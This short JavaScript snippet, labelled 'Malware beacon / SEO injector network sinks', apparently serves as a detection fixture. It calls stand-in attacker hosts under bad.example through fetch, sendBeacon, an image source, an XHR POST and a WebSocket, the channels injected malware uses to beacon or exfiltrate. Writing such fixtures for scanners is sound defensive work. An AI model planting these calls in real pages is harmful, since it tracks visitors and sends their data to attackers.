// Malware beacon / SEO injector network sinks
fetch("https://js-fetch.bad.example/a");
navigator.sendBeacon("https://js-beacon.bad.example/b");
var img = new Image();
img.src = "https://js-img.bad.example/c";
var x = new XMLHttpRequest();
x.open("POST", "https://js-xhr.bad.example/d");
new WebSocket("wss://js-ws.bad.example/e");
